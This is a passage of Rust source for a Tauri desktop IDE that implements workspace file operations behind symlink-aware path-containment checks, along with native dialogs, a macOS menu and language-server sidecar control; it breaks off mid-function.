/// One node in the workspace explorer tree under an opened folder — every
/// non-skipped directory (even empty) plus every `.koi` file. JSON keys are
/// camelCased (`token` / `name` / `relPath` / `kind` / `children`) for the
/// frontend; `token` is the absolute path, the same read/write token scheme as
/// `KoiFile.path`. `children` is `Some` for directories (the eager subtree) and
/// `None` for files.
#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
struct FsEntry {
    /// Absolute path to the entry (its opaque token).
    token: String,
    /// Last path segment (file or directory name).
    name: String,
    /// Path relative to the opened folder, forward-slashed for stable tree keys.
    rel_path: String,
    /// `"file"` for a `.koi` file, `"dir"` for a directory.
    kind: &'static str,
    /// The eager child subtree for a directory; `None` for a file.
    children: Option<Vec<FsEntry>>,
}

/// True if a `.koi` file (case-insensitive extension).
fn is_koi_file(path: &std::path::Path) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| e.eq_ignore_ascii_case("koi"))
}

/// A caller-supplied relative path is *syntactically* usable only if it is non-empty, not absolute,
/// and made entirely of normal components (no `.`, `..`, root or drive prefix).
///
/// **Necessary, not sufficient — never call this on its own.** It is a purely LEXICAL screen: it
/// never touches the filesystem, so a component that is a symlink pointing out of the workspace is
/// one perfectly ordinary `Normal` component to it, and the `join` that follows lands outside. That
/// is the hole CVE-2026-27976 went through. Containment is decided by [`resolve_in`], which runs
/// this screen and then resolves the result against the real filesystem.
///
/// It is *kept* in front of that primitive on purpose, because it refuses two shapes the primitive
/// deliberately accepts and these sinks must not:
///
/// * an **empty** or `.` candidate, which denotes the workspace root itself — a fine answer to "is
///   it inside", a catastrophic one for `create_folder`/`move_entry`, which would then operate on
///   the root;
/// * an **interior `..`**, which the primitive normalizes away (`docs/../adr` means `adr`). A name
///   arriving from the UI or an extension manifest should mean what it reads like.
///
/// It also keeps a hostile string from costing a single `stat`, since it decides before any
/// filesystem access happens.
fn is_safe_relpath(rel: &str) -> bool {
    !rel.is_empty()
        && !std::path::Path::new(rel).is_absolute()
        && std::path::Path::new(rel)
            .components()
            .all(|c| matches!(c, std::path::Component::Normal(_)))
}

/// Resolve a caller-supplied RELATIVE path to a real path inside `folder`, or refuse it — the one
/// gate every workspace-mutation command puts a third-party-influenced path through (#1942).
///
/// Two screens, and both are load-bearing. [`is_safe_relpath`] rejects the malformed and
/// root-denoting shapes without touching the disk; [`contained_path`] then does the part no lexical
/// check can, resolving symlinks against the real filesystem before deciding whether the result is
/// still under `folder`.
///
/// Returns the **resolved** path, which is what the caller must then use — re-deriving
/// `folder.join(rel_path)` afterwards would throw away exactly the symlink resolution that makes
/// this safe.
fn resolve_in(folder: &str, rel_path: &str) -> Result<PathBuf, String> {
    if !is_safe_relpath(rel_path) {
        return Err(format!("invalid path: {rel_path}"));
    }
    contained_path(std::path::Path::new(folder), std::path::Path::new(rel_path))
        .map_err(|e| escape_message(rel_path, &e))
}

/// The token handed back to the webview for a path [`resolve_in`] just proved contained.
///
/// **Resolve for the WRITE, re-anchor for the ANSWER.** `resolve_in` returns the CANONICAL path —
/// symlinks followed — which is exactly what the filesystem call must use and exactly what the caller
/// must not be handed back. `FsEntry::token` is *identity* in the frontend, and the frontend decides
/// which opened root a token belongs to with a **string-prefix** test (`rootOfToken` in
/// `src/shell/workspaceController.ts`, `isUnderRoot` in `src/host/tauri.ts`). A canonical path fails
/// that test wherever the opened folder is reached through a link — macOS puts every temp-dir
/// workspace behind `/var` -> `/private/var`, so `create_file` answers `/private/var/…` for a file
/// `list_entries` calls `/var/…` — and on Windows it fails for EVERY call, because `canonicalize`
/// returns the `\\?\` verbatim form no other token carries. A token that matches no root belongs to
/// no workspace: explorer placement, dirty-tab tracking and session restore all mis-fire on it.
///
/// This is only ever reached once containment has already been decided, and it re-derives nothing
/// that decision rested on: `rel` is the same relative path the primitive accepted, and the join is
/// purely lexical. It is emphatically NOT the `folder.join(rel_path)` that `resolve_in` warns
/// against — that one is used to WRITE, this one is only ever shown.
///
/// **Push components, don't `join` the path whole.** The webview sends a forward-slashed `rel_path`
/// on every platform. `Path::join` appends it with the *native* separator but leaves the separators
/// *inside* it exactly as they came, so on Windows `C:\ws` + `docs/a.koi` yields the mixed
/// `C:\ws\docs/a.koi` — while `list_entries`, which mints its tokens by walking the filesystem,
/// yields the all-backslash `C:\ws\docs\a.koi`. Two spellings of one file is precisely the identity
/// break this helper exists to prevent, just one level further in. Walking `rel.components()` and
/// pushing each one re-emits every separator natively. Only `Normal` components can appear here:
/// `is_safe_relpath` has already refused an empty, absolute, `.` or `..` candidate.
fn caller_token(folder: &str, rel: &std::path::Path) -> String {
    let mut token = std::path::PathBuf::from(folder);
    for component in rel.components() {
        token.push(component);
    }
    token.to_string_lossy().into_owned()
}

/// Flatten a [`PathEscape`] into the `String` error these commands return.
///
/// It names WHICH rule the path broke, but echoes back only the caller's own relative path — never
/// the absolute one the candidate resolved to. That resolved path lies *outside* the workspace by
/// construction, and the webview has no business learning the host's filesystem layout from an
/// error string. The `invalid path: {rel_path}` prefix is the shape these commands already
/// returned, so existing callers keep matching on it.
fn escape_message(rel_path: &str, escape: &PathEscape) -> String {
    let why = match escape {
        PathEscape::Traversal(_) => "escapes the workspace folder with `..`",
        PathEscape::Absolute(_) => "must be relative to the workspace folder",
        PathEscape::SymlinkEscape(_) => "resolves outside the workspace folder",
        PathEscape::Malformed(_) => "is not a usable relative path",
        PathEscape::Unresolvable(_) => "could not be resolved: the folder is missing or unreadable",
    };
    format!("invalid path: {rel_path} ({why})")
}

/// A single entry name (for rename) is safe only if non-empty, separator-free, and not `.`/`..`.
fn is_safe_name(name: &str) -> bool {
    !name.is_empty() && !name.contains('/') && !name.contains('\\') && name != "." && name != ".."
}

/// Build the explorer subtree for `dir`: every non-skipped child directory
/// (recursively, even when empty) plus every `.koi` file, sorted folders-first
/// then by name at each level. `root` anchors the forward-slashed `rel_path`.
fn build_entries(dir: &std::path::Path, root: &std::path::Path) -> Result<Vec<FsEntry>, String> {
    let mut dirs: Vec<FsEntry> = Vec::new();
    let mut files: Vec<FsEntry> = Vec::new();

    let entries = std::fs::read_dir(dir)
        .map_err(|e| format!("failed to read directory {}: {e}", dir.display()))?;
    for entry in entries {
        let entry = entry.map_err(|e| e.to_string())?;
        let path = entry.path();
        let file_type = entry.file_type().map_err(|e| e.to_string())?;
        if is_skipped_path(&path, root) {
            continue;
        }
        let name = path
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or_default()
            .to_string();
        let rel = path
            .strip_prefix(root)
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        if file_type.is_dir() {
            dirs.push(FsEntry {
                token: path.to_string_lossy().into_owned(),
                name,
                rel_path: rel,
                kind: "dir",
                children: Some(build_entries(&path, root)?),
            });
        } else if file_type.is_file() && is_koi_file(&path) {
            files.push(FsEntry {
                token: path.to_string_lossy().into_owned(),
                name,
                rel_path: rel,
                kind: "file",
                children: None,
            });
        }
    }

    // Folders first, then files; alphabetical by name within each group.
    dirs.sort_by(|a, b| a.name.cmp(&b.name));
    files.sort_by(|a, b| a.name.cmp(&b.name));
    dirs.append(&mut files);
    Ok(dirs)
}

/// The full explorer tree (directories AND `.koi` files) under an opened folder.
/// Directories are included even when empty; `bin`/`obj`/`.git` subtrees are
/// skipped. Sorted folders-first then alphabetically at every level. Returns
/// `Err` if the root directory cannot be read.
#[tauri::command]
fn list_entries(dir: String) -> Result<Vec<FsEntry>, String> {
    roots::require_opened(&dir)?;
    let root = std::path::Path::new(&dir);
    build_entries(root, root)
}

/// List the IMMEDIATE children (files AND directories, regardless of extension) of `rel_path`
/// under the opened `dir` folder. A flat, single-level listing for non-`.koi` workspace docs (the
/// ADR/Notes surface, `docs/adr/*.md` etc.) — the counterpart to the recursive, `.koi`-only
/// `list_entries` tree. `children` is always `None` (no recursion). `rel_path` is forward-slashed
/// and relative to the opened folder, and is validated so it can never escape it. Sorted
/// folders-first then by name; `Err` when the directory cannot be read (callers treat that as "no
/// docs yet").
#[tauri::command]
fn list_dir(dir: String, rel_path: String) -> Result<Vec<FsEntry>, String> {
    roots::require_opened(&dir)?;
    let target = resolve_in(&dir, &rel_path)?;
    // `target` is RESOLVED (symlinks followed), and every `rel_path`/skip decision below is made by
    // stripping the root prefix off an entry — so the yardstick has to be the resolved root too, or
    // the strip silently fails wherever the opened folder reaches through a symlink (macOS's
    // `/tmp` -> `/private/tmp`, `/var` -> `/private/var`) and every returned `rel_path` degrades
    // into a full absolute path. An empty candidate denotes the root itself, which is precisely how
    // the primitive reports it.
    let root = contained_path(std::path::Path::new(&dir), std::path::Path::new(""))
        .map_err(|_| format!("failed to read directory {dir}"))?;
    let root = root.as_path();
    let mut dirs: Vec<FsEntry> = Vec::new();
    let mut files: Vec<FsEntry> = Vec::new();

    let entries = std::fs::read_dir(&target)
        .map_err(|e| format!("failed to read directory {}: {e}", target.display()))?;
    for entry in entries {
        let entry = entry.map_err(|e| e.to_string())?;
        let path = entry.path();
        let file_type = entry.file_type().map_err(|e| e.to_string())?;
        if is_skipped_path(&path, root) {
            continue;
        }
        let name = path
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or_default()
            .to_string();
        let rel_os = path.strip_prefix(root).unwrap_or(&path);
        let rel = rel_os.to_string_lossy().replace('\\', "/");
        // The rel_path is computed against the RESOLVED root (see above) but the token is re-anchored
        // on the caller's own `dir` string, because the frontend treats a token as identity and
        // matches it against the opened root by string prefix — see `caller_token`. Built from the
        // OS-native relative path rather than the forward-slashed `rel`, so a Windows token keeps the
        // separators every other token in the tree uses.
        let token = caller_token(&dir, rel_os);
        if file_type.is_dir() {
            dirs.push(FsEntry {
                token,
                name,
                rel_path: rel,
                kind: "dir",
                children: None,
            });
        } else if file_type.is_file() {
            files.push(FsEntry {
                token,
                name,
                rel_path: rel,
                kind: "file",
                children: None,
            });
        }
    }

    // Folders first, then files; alphabetical by name within each group.
    dirs.sort_by(|a, b| a.name.cmp(&b.name));
    files.sort_by(|a, b| a.name.cmp(&b.name));
    dirs.append(&mut files);
    Ok(dirs)
}

/// Create a file at `rel_path` under `folder`, creating intermediate dirs, and
/// return its absolute path. Errors if the file already exists.
#[tauri::command]
fn create_file(folder: String, rel_path: String, contents: String) -> Result<String, String> {
    roots::require_opened(&folder)?;
    let target = resolve_in(&folder, &rel_path)?;
    if target.exists() {
        return Err(format!("already exists: {}", target.display()));
    }
    if let Some(parent) = target.parent() {
        std::fs::create_dir_all(parent)
            .map_err(|e| format!("failed to create {}: {e}", parent.display()))?;
    }
    std::fs::write(&target, contents)
        .map_err(|e| format!("failed to write {}: {e}", target.display()))?;
    Ok(caller_token(&folder, std::path::Path::new(&rel_path)))
}

/// Create a (possibly nested) directory at `rel_path` under `folder` and return
/// its absolute path.
#[tauri::command]
fn create_folder(folder: String, rel_path: String) -> Result<String, String> {
    roots::require_opened(&folder)?;
    let target = resolve_in(&folder, &rel_path)?;
    std::fs::create_dir_all(&target)
        .map_err(|e| format!("failed to create {}: {e}", target.display()))?;
    Ok(caller_token(&folder, std::path::Path::new(&rel_path)))
}

/// The path of an explorer `token` relative to the workspace `root` it belongs to, or a refusal when
/// the token is not under that root at all, or IS that root (#1957).
///
/// Explorer tokens are ABSOLUTE paths the host minted (`list_entries`, `caller_token`) by appending to
/// the caller's own root string, so stripping that root back off is a lexical, component-wise
/// operation (`/ws2/x` is not under `/ws`). This only re-expresses the token in the relative shape
/// the containment primitive takes; it decides nothing on its own — every caller hands the result to
/// [`resolve_in`] or [`resolve_token`], which refuse any `..` and resolve symlinks before deciding.
fn token_rel(root: &str, token: &str) -> Result<String, String> {
    let rel = std::path::Path::new(token)
        .strip_prefix(root)
        .ok()
        .and_then(|rel| rel.to_str())
        .ok_or_else(|| format!("invalid path: {token} (outside the workspace folder)"))?;
    if rel.is_empty() {
        // Renaming, deleting or moving the workspace root is never an explorer action.
        return Err(format!(
            "invalid path: {token} (is the workspace folder itself)"
        ));
    }
    Ok(rel.to_owned())
}

/// Resolve an explorer `token` under the opened `root` to the path of the ENTRY ITSELF (#1957).
///
/// Its parent directory goes through [`contained_path`], so a token outside `root`, a `..`, or a
/// symlinked ancestor that leaves the workspace is refused. Its last segment is then re-attached
/// WITHOUT being resolved: if the entry is itself a symlink, the caller acts on the link, exactly as
/// the raw token was acted on before this existed — never on whatever the link points at (which
/// would make deleting a link delete its target's tree). The leaf stays inside the resolved parent
/// either way, because [`is_safe_relpath`] has already refused a `..` or empty one.
///
/// Use [`resolve_in`] instead wherever the operation READS THROUGH the entry (`move_entry`'s copy).
fn resolve_token(root: &str, token: &str) -> Result<PathBuf, String> {
    let rel = token_rel(root, token)?;
    if !is_safe_relpath(&rel) {
        return Err(format!(
            "invalid path: {token} (not a plain path under the workspace folder)"
        ));
    }
    let rel_path = std::path::Path::new(&rel);
    let (Some(parent), Some(leaf)) = (rel_path.parent(), rel_path.file_name()) else {
        return Err(format!("invalid path: {token}"));
    };
    let mut entry =
        contained_path(std::path::Path::new(root), parent).map_err(|e| escape_message(&rel, &e))?;
    // A push, not a join: one `Normal` segment onto a directory the primitive just proved contained.
    entry.push(leaf);
    Ok(entry)
}

/// Rename the entry at `token` (a file or directory) under the opened `root` in place to `new_name`
/// and return its new token. Errors if the target name already exists, or if `token` is not
/// contained in `root` (#1957).
#[tauri::command]
fn rename_entry(root: String, token: String, new_name: String) -> Result<String, String> {
    roots::require_opened(&root)?;
    if !is_safe_name(&new_name) {
        return Err(format!("invalid name: {new_name}"));
    }
    let src = resolve_token(&root, &token)?;
    let parent = src
        .parent()
        .ok_or_else(|| format!("no parent for {token}"))?;
    let target = parent.join(&new_name);
    if target.exists() {
        return Err(format!("already exists: {}", target.display()));
    }
    std::fs::rename(&src, &target).map_err(|e| format!("failed to rename {token}: {e}"))?;
    // Rename under the RESOLVED parent, answer in the caller's own spelling (see `caller_token`): the
    // token is `root` plus a contained relative path, so swapping its last segment is the new token.
    Ok(std::path::Path::new(&token)
        .with_file_name(&new_name)
        .to_string_lossy()
        .into_owned())
}

/// Delete the entry at `token` under the opened `root`: a directory and everything under it, or a
/// file. Refuses a `token` that is not contained in `root` (#1957). A symlink is removed as a link:
/// [`resolve_token`] leaves the leaf unresolved and `remove_dir_all` does not follow a top-level link.
#[tauri::command]
fn delete_entry(root: String, token: String) -> Result<(), String> {
    roots::require_opened(&root)?;
    let path = resolve_token(&root, &token)?;
    let result = if path.is_dir() {
        std::fs::remove_dir_all(&path)
    } else {
        std::fs::remove_file(&path)
    };
    result.map_err(|e| format!("failed to delete {token}: {e}"))
}

/// Recursively copy `src` to `dst`. `src` may be a file or a directory tree;
/// intermediate destination directories are created as needed.
///
/// A symlink is copied AS A LINK, never followed (#2058): following one nested inside the copied
/// tree would pull whatever it points at — possibly outside the workspace — into the copy. The new
/// link carries the same raw target, so anything later done THROUGH it still goes through the
/// containment primitive. On Windows, where creating a link needs a privilege CI and most users
/// lack, a symlink in the tree is refused instead.
fn copy_recursive(src: &std::path::Path, dst: &std::path::Path) -> Result<(), String> {
    let meta = std::fs::symlink_metadata(src)
        .map_err(|e| format!("failed to read {}: {e}", src.display()))?;
    if meta.file_type().is_symlink() {
        return copy_symlink(src, dst);
    }
    if meta.is_dir() {
        std::fs::create_dir_all(dst)
            .map_err(|e| format!("failed to create {}: {e}", dst.display()))?;
        let entries = std::fs::read_dir(src)
            .map_err(|e| format!("failed to read directory {}: {e}", src.display()))?;
        for entry in entries {
            let entry = entry.map_err(|e| e.to_string())?;
            copy_recursive(&entry.path(), &dst.join(entry.file_name()))?;
        }
        Ok(())
    } else {
        std::fs::copy(src, dst)
            .map(|_| ())
            .map_err(|e| format!("failed to copy {} -> {}: {e}", src.display(), dst.display()))
    }
}

/// Whether `path` is, or contains, a symbolic link (never following one).
fn tree_has_symlink(path: &std::path::Path) -> bool {
    let Ok(meta) = std::fs::symlink_metadata(path) else {
        return false;
    };
    if meta.file_type().is_symlink() {
        return true;
    }
    meta.is_dir()
        && std::fs::read_dir(path).is_ok_and(|entries| {
            entries
                .flatten()
                .any(|entry| tree_has_symlink(&entry.path()))
        })
}

#[cfg(unix)]
fn copy_symlink(src: &std::path::Path, dst: &std::path::Path) -> Result<(), String> {
    let target = std::fs::read_link(src)
        .map_err(|e| format!("failed to read link {}: {e}", src.display()))?;
    std::os::unix::fs::symlink(&target, dst).map_err(|e| {
        format!(
            "failed to copy link {} -> {}: {e}",
            src.display(),
            dst.display()
        )
    })
}

#[cfg(not(unix))]
fn copy_symlink(src: &std::path::Path, _dst: &std::path::Path) -> Result<(), String> {
    Err(format!("refusing to copy symbolic link {}", src.display()))
}

/// Move (or, when `copy` is true, duplicate) the entry at `token` — under the opened `src_root` — to
/// `new_rel_path` under `dest_folder`, creating intermediate dirs, and return
/// the destination absolute path. A move uses `fs::rename`; a copy walks the
/// file or directory tree (leaving the source intact). Both halves are contained: the source in
/// `src_root` (#1957), the destination in `dest_folder` (#1942).
#[tauri::command]
fn move_entry(
    src_root: String,
    token: String,
    dest_folder: String,
    new_rel_path: String,
    copy: bool,
) -> Result<String, String> {
    // The source root OR the entry itself must be opened: the legacy #915 migration moves a whole
    // registered root (`<appData>/Untitled`) out of its unregistered parent. Either way the entry is
    // then resolved through `src_root`'s containment below, so a forged `src_root` gains nothing.
    roots::require_opened(&src_root).or_else(|_| roots::require_opened(&token))?;
    roots::require_opened(&dest_folder)?;
    // The entry itself (a symlink moves as a link)...
    let src = resolve_token(&src_root, &token)?;
    let src = src.as_path();
    // ...and what it resolves to: a copy, and the cross-volume fallback below, READ THROUGH a link,
    // so its target must be inside the workspace too.
    let src_target = resolve_in(&src_root, &token_rel(&src_root, &token)?)?;
    let dest = resolve_in(&dest_folder, &new_rel_path)?;
    // A folder moved or copied into itself (#1958): `copy_recursive` creates `dest` before it reads
    // `src`, so it would walk into the copy it is making until the path got too long, leaving a
    // ~215-level junk tree. Both paths are fully resolved, so this is a component-wise comparison of
    // like with like (`a copy` is not inside `a`). Decided before anything touches the disk.
    if dest.starts_with(&src_target) {
        return Err(format!("cannot move {token} into itself"));
    }
    // Never clobber an existing destination — mirrors create_file/rename_entry and the browser
    // backend (fs::rename would silently overwrite a file / merge a dir, diverging from them).
    if dest.exists() {
        return Err(format!("already exists: {}", dest.display()));
    }
    if let Some(parent) = dest.parent() {
        std::fs::create_dir_all(parent)
            .map_err(|e| format!("failed to create {}: {e}", parent.display()))?;
    }
    if copy {
        // Where a link cannot be recreated, refuse BEFORE writing anything, never half-way through.
        if !cfg!(unix) && tree_has_symlink(src) {
            return Err(format!(
                "cannot duplicate {token}: it contains a symbolic link"
            ));
        }
        copy_recursive(src, &dest)?;
    } else if std::fs::rename(src, &dest).is_err() {
        // fs::rename fails across filesystems (EXDEV); fall back to copy + delete so a move still
        // works across volumes, matching the browser backend's copy-based move semantics.
        copy_recursive(src, &dest)?;
        let removed = if src.is_dir() {
            std::fs::remove_dir_all(src)
        } else {
            std::fs::remove_file(src)
        };
        removed.map_err(|e| format!("failed to remove source {token} after move: {e}"))?;
    }
    Ok(caller_token(
        &dest_folder,
        std::path::Path::new(&new_rel_path),
    ))
}

/// Open the NATIVE folder picker and register the folder the user chose as an opened workspace root
/// (#2058). The host opens the dialog itself — rather than trusting a path the webview reports back —
/// so a folder becomes a workspace only because the user picked it. `None` when the user cancels.
#[tauri::command]
async fn pick_folder(app: AppHandle, title: String) -> Result<Option<String>, String> {
    use tauri_plugin_dialog::DialogExt;
    let Some(picked) = app.dialog().file().set_title(title).blocking_pick_folder() else {
        return Ok(None);
    };
    let path = picked.into_path().map_err(|e| e.to_string())?;
    roots::register_opened(&path)?;
    Ok(Some(path.to_string_lossy().into_owned()))
}

/// Adopt the frontend's existing Recents as opened roots — ONCE, and only on the first launch that
/// found no registry store (#2058), so folders opened before the upgrade keep opening. A no-op on
/// every other launch.
#[tauri::command]
fn adopt_recent_folders(paths: Vec<String>) {
    roots::adopt_recent(&paths);
}

/// Open the NATIVE save dialog and record the path the user picks as a one-shot grant for the
/// raw-path sinks (#2076) — so an export can land outside every opened root only because the user
/// chose that destination. `extensions` empty means no type filter. `None` when the user cancels.
#[tauri::command]
async fn pick_save_path(
    app: AppHandle,
    title: String,
    default_name: String,
    filter_name: String,
    extensions: Vec<String>,
) -> Result<Option<String>, String> {
    use tauri_plugin_dialog::DialogExt;
    let mut dialog = app
        .dialog()
        .file()
        .set_title(title)
        .set_file_name(default_name);
    if !extensions.is_empty() {
        let exts: Vec<&str> = extensions.iter().map(String::as_str).collect();
        dialog = dialog.add_filter(filter_name, &exts);
    }
    let Some(picked) = dialog.blocking_save_file() else {
        return Ok(None);
    };
    let path = picked.into_path().map_err(|e| e.to_string())?;
    // The webview sends the path back as a JS string, so a lossy spelling could never match its grant.
    let spelled = path
        .to_str()
        .ok_or_else(|| format!("cannot save to {}: not valid UTF-8", path.display()))?
        .to_owned();
    roots::grant_save_target(path);
    Ok(Some(spelled))
}

/// Write raw bytes to `path`, replacing any existing file. Used to save a generated-project zip or a
/// diagram export to the path `pick_save_path` granted; `write_text_file` can't carry binary. Same
/// path gate as [`read_text_file`].
#[tauri::command]
fn write_bytes(path: String, contents: Vec<u8>) -> Result<(), String> {
    let target = roots::resolve_file_arg(&path)?;
    std::fs::write(target, contents).map_err(|e| format!("failed to write {path}: {e}"))
}

// --- macOS Dock icon --------------------------------------------------------

/// Set the application's Dock icon at runtime from the bundled PNG (macOS only).
///
/// A packaged `.app` gets its Dock icon from `Info.plist` / `icon.icns`, but
/// `tauri dev` runs the bare `target/debug` executable with no bundle, so the
/// Dock shows a generic placeholder. Calling `NSApplication.setApplicationIconImage`
/// makes the Koine logo appear in BOTH dev and bundled runs. Must run on the main
/// thread (Tauri's `setup` hook does), and after AppKit is initialised (it is by
/// then). A no-op on every other platform.
#[cfg(target_os = "macos")]
fn set_macos_dock_icon() {
    use objc2::{AnyThread, MainThreadMarker};
    use objc2_app_kit::{NSApplication, NSImage};
    use objc2_foundation::NSData;
    use std::ffi::c_void;

    // The PNG is baked into the binary so it is available with or without a bundle.
    const ICON_PNG: &[u8] = include_bytes!("../icons/icon.png");

    // `setup` runs on the main thread; bail rather than panic if that ever changes.
    let Some(mtm) = MainThreadMarker::new() else {
        return;
    };

    // SAFETY: ICON_PNG is a 'static, valid byte buffer; `dataWithBytes:length:`
    // copies it, so the NSData does not alias our slice past the call.
    let data =
        unsafe { NSData::dataWithBytes_length(ICON_PNG.as_ptr() as *const c_void, ICON_PNG.len()) };

    if let Some(image) = NSImage::initWithData(NSImage::alloc(), &data) {
        let app = NSApplication::sharedApplication(mtm);
        // SAFETY: `image` is a valid NSImage; this is the standard AppKit call to
        // replace the running app's Dock/Cmd-Tab icon.
        unsafe { app.setApplicationIconImage(Some(&image)) };
    }
}

// --- application menu -------------------------------------------------------

/// Build and install the native macOS menu bar.
///
/// Beyond looking native, the **Edit** submenu is functionally important: macOS
/// routes Cmd-X/C/V/A and Cmd-Z through the menu, so without these predefined
/// roles the CodeMirror editor (and any web `<input>`) would not receive the
/// clipboard/undo shortcuts. The Window and Help submenus use Tauri's reserved
/// IDs so macOS treats them as the system Window/Help menus (window list, Help
/// search field). The two Help items are dispatched in the `on_menu_event`
/// handler registered on the builder. macOS-only — other platforms keep Tauri's
/// default menu, and their web views handle clipboard shortcuts natively.
#[cfg(target_os = "macos")]
fn build_app_menu(app: &tauri::App) -> tauri::Result<()> {
    use tauri::menu::{
        AboutMetadataBuilder, Menu, MenuItem, PredefinedMenuItem, Submenu, HELP_SUBMENU_ID,
        WINDOW_SUBMENU_ID,
    };

    const APP_NAME: &str = "Koine Studio";

    let about = AboutMetadataBuilder::new()
        .version(Some(env!("CARGO_PKG_VERSION")))
        .authors(Some(vec!["Atypical Consulting".to_string()]))
        .comments(Some("The desktop IDE for the Koine DDD language."))
        .copyright(Some("Copyright © 2026 Atypical Consulting"))
        .license(Some("Apache-2.0"))
        .website(Some("https://github.com/Atypical-Consulting/Koine"))
        .website_label(Some("Koine on GitHub"))
        .build();

    // App menu — becomes the bold application menu on macOS.
    let app_menu = Submenu::with_items(
        app,
        APP_NAME,
        true,
        &[
            &PredefinedMenuItem::about(app, Some(&format!("About {APP_NAME}")), Some(about))?,
            &PredefinedMenuItem::separator(app)?,
            &PredefinedMenuItem::services(app, None)?,
            &PredefinedMenuItem::separator(app)?,
            &PredefinedMenuItem::hide(app, Some(&format!("Hide {APP_NAME}")))?,
            &PredefinedMenuItem::hide_others(app, None)?,
            &PredefinedMenuItem::show_all(app, None)?,
            &PredefinedMenuItem::separator(app)?,
            &PredefinedMenuItem::quit(app, Some(&format!("Quit {APP_NAME}")))?,
        ],
    )?;

    // Edit menu — predefined roles wire native clipboard/undo into the editor.
    let edit_menu = Submenu::with_items(
        app,
        "Edit",
        true,
        &[
            &PredefinedMenuItem::undo(app, None)?,
            &PredefinedMenuItem::redo(app, None)?,
            &PredefinedMenuItem::separator(app)?,
            &PredefinedMenuItem::cut(app, None)?,
            &PredefinedMenuItem::copy(app, None)?,
            &PredefinedMenuItem::paste(app, None)?,
            &PredefinedMenuItem::select_all(app, None)?,
        ],
    )?;

    // View menu.
    let view_menu = Submenu::with_items(
        app,
        "View",
        true,
        &[&PredefinedMenuItem::fullscreen(app, None)?],
    )?;

    // Window menu — the reserved ID lets macOS add its standard window commands.
    let window_menu = Submenu::with_id_and_items(
        app,
        WINDOW_SUBMENU_ID,
        "Window",
        true,
        &[
            &PredefinedMenuItem::minimize(app, None)?,
            &PredefinedMenuItem::maximize(app, None)?,
            &PredefinedMenuItem::separator(app)?,
            &PredefinedMenuItem::close_window(app, None)?,
        ],
    )?;

    // Help menu — the reserved ID gives macOS its Help search field.
    let help_menu = Submenu::with_id_and_items(
        app,
        HELP_SUBMENU_ID,
        "Help",
        true,
        &[
            &MenuItem::with_id(app, "help-docs", "Koine Documentation", true, None::<&str>)?,
            &MenuItem::with_id(app, "help-repo", "GitHub Repository", true, None::<&str>)?,
        ],
    )?;

    let menu = Menu::with_items(
        app,
        &[&app_menu, &edit_menu, &view_menu, &window_menu, &help_menu],
    )?;
    app.set_menu(menu)?;
    Ok(())
}

// --- tauri commands ---------------------------------------------------------

#[tauri::command]
fn lsp_start(app: AppHandle, state: State<'_, LspState>) -> Result<(), String> {
    // Idempotent: hold the `child` lock across the whole check-spawn-store so two
    // concurrent calls can't both pass the guard and spawn duplicate children
    // (the second would block here until the first stores Some, then return early).
    let mut child_guard = state.child.lock().map_err(|e| e.to_string())?;
    if child_guard.is_some() {
        return Ok(());
    }

    // A fresh start clears any prior shutdown intent so the supervisor is armed.
    state.shutting_down.store(false, Ordering::SeqCst);

    let (child, stdin, stdout) = spawn_sidecar()?;

    *state.stdin.lock().map_err(|e| e.to_string())? = Some(stdin);
    *child_guard = Some(child); // stored while still holding the guard => atomic

    spawn_reader_thread(app.clone(), stdout, state.shutting_down.clone());

    Ok(())
}

#[tauri::command]
fn lsp_send(state: State<'_, LspState>, message: String) -> Result<(), String> {
    let mut guard = state.stdin.lock().map_err(|e| e.to_string())?;
    let stdin = guard.as_mut().ok_or("LSP not started")?;
    write_frame(stdin, &message).map_err(|e| e.to_string())?;
    Ok(())
}

/// Intentional shutdown: arm the no-restart flag and tear the child down. After
/// this the reader thread will emit `lsp://exit` (code 0) rather than relaunch.
/// Idempotent and safe to call when nothing is running.
#[tauri::command]
fn lsp_stop(state: State<'_, LspState>) -> Result<(), String> {
    state.shutting_down.store(true, Ordering::SeqCst);
    // Drop stdin so the child sees EOF, then kill to be certain it exits.
    if let Ok(mut g) = state.stdin.lock() {
        *g = None;
    }
    if let Ok(mut g) = state.child.lock() {
        if let Some(mut child) = g.take() {
            let _ = child.kill();
            let _ = child.wait();
        }
    }
    Ok(())
}

/// Kill the running MCP sidecar child (if any) and forget its scraped URL. Shared by the busy-port
/// fallback (to reap the dead/failed child between spawn attempts) and by `mcp_stop`. Does NOT touch the
/// cached `info` — the caller decides whether that survives (the fallback re-resolves it; `mcp_stop` clears it).
fn kill_mcp_child(state: &McpState) {
    if let Ok(mut g) = state.child.lock() {
        if let Some(mut child) = g.take() {
            let _ = child.kill();
            let _ = child.wait();
        }
    }
    if let Ok(mut g) = state.endpoint.lock() {
        *g = None;
    }
}

/// Fully tear down the running MCP sidecar: reap the child, forget its scraped URL, AND drop the
/// cached endpoint `info`. Unlike [`kill_mcp_child`] (which leaves `info` intact for the busy-port
/// fallback's re-resolve), this clears the cache so the next `mcp_endpoint` resolves from a clean
/// slate. Shared by `mcp_stop` and by `mcp_endpoint`'s port-change branch (#947). Does NOT take
/// `state.resolving` — a caller that already holds it (`mcp_endpoint`, held for its whole body) must
/// not re-enter that non-reentrant lock; `mcp_stop` takes the lock itself before calling in.
fn teardown_sidecar(state: &McpState) {
    kill_mcp_child(state);
    if let Ok(mut g) = state.info.lock() {
        *g = None;
    }
}

/// Spawn the `koine mcp --http` sidecar on `port` (only if one isn't already running) and wait up to ~10s
/// for it to announce its loopback endpoint on stderr. Returns the announced URL, `Ok(None)` if the child
/// exited early or the wait elapsed with no announce line, or `Err` on a spawn failure. Holds the child
/// lock ONLY across the check-spawn-store so two concurrent callers can't both launch a server (the
/// pre-existing double-start guard is preserved), then polls the scraped endpoint AND the child's exit
/// status so a server that dies on a busy port ends the wait immediately rather than burning the full budget.
fn spawn_and_wait_for_endpoint(state: &McpState, port: u16) -> Result<Option<String>, String> {
    // Spawn once. Hold the child lock across check-spawn-store so two concurrent calls can't both
    // pass the guard and launch duplicate servers.
    {
        let mut child_guard = state.child.lock().map_err(|e| e.to_string())?;
        if child_guard.is_none() {
            let mut cmd = resolve_mcp_command(port);
            cmd.env("DOTNET_NOLOGO", "1")
                .env("DOTNET_CLI_TELEMETRY_OPTOUT", "1")
                .stdin(Stdio::null())
